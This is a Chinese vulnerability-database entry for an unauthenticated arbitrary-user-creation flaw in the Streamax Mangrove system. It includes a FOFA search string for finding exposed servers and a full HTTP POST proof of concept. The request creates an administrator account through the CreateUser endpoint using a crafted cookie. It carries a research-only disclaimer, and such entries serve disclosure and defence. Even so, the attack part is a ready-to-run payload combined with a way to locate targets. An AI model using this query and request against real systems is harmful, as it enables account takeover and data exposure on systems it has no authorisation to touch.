---
title: 锐明技术Mangrove系统任意用户创建漏洞
cve: ''
severity: 高危
type: 账户认证体系漏洞
vendor: ''
product: Mangrove
published: '2024-10-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/64fe7f01-98af-4f0d-b2be-5d87bdb9143e
biupoc_url: https://poc.biu.life/ti/BuBP70y4tPDW8ssy3uu3EXT1bFsaNxxq-dDXnBCxLkGPC_QdX6jq-BlcmeZG2ChJ8-fUAr8XKXYT55OXHUpHx1iUTsD8LCkgR8CZvLE
references: []
---

# 锐明技术Mangrove系统任意用户创建漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BuBP70y4tPDW8ssy3uu3EXT1bFsaNxxq-dDXnBCxLkGPC_QdX6jq-BlcmeZG2ChJ8-fUAr8XKXYT55OXHUpHx1iUTsD8LCkgR8CZvLE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：账户认证体系漏洞
- **影响产品**：Mangrove
- **收录日期**：2024-10-11
- **PoC 状态**：Public

## 描述

锐明技术Mangrove系统 /Mvsp/RoleUserInfo/Default.do?Action=CreateUser 接口处存在任意用户创建漏洞，未经身份验证的远程攻击者可以利用此漏洞创建管理员账户，从而接管系统后台，造成信息泄露，导致系统处于极不安全的状态。

## PoC

```http
## 锐明技术Mangrove系统任意用户创建漏洞



锐明技术Mangrove系统任意用户创建漏洞，远程攻击者可以利用此漏洞创建管理员账户，从而接管系统后台，造成信息泄露，导致系统处于极不安全的状态。



## fofa



```

body="Mvsp/RegisterLogin/Default.do"

```



## poc



```javascript

POST /Mvsp/RoleUserInfo/Default.do?Action=CreateUser&Type=post&DataType=Text&Guid=1721290869914 HTTP/1.1

Host: 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Upgrade-Insecure-Requests: 1

Accept-Encoding: gzip, deflate

Cookie: MVSP.U=VUlEPTEmVU49YWRtaW4yJkdJRD0xJlJJRD0x;

Content-Type: application/x-www-form-urlencoded

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0



UserId=&GroupPower=1&VehiclePower=&UserName=poiuy&RoleId=1&GroupId=1&ValidTime=&VideoTime=1&Enable=1&TelNo=1&Flow=&WarningFlow=&RealFlow=&MonthlyTime=&Description=&Email=&Password=test1234

```



![image-20241012131926688](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202410121319743.png)
```

独立文件：[`pocs/2024/2024_锐明技术mangrove系统任意用户创建漏洞.http`](../../pocs/2024/2024_锐明技术mangrove系统任意用户创建漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/64fe7f01-98af-4f0d-b2be-5d87bdb9143e
- 无
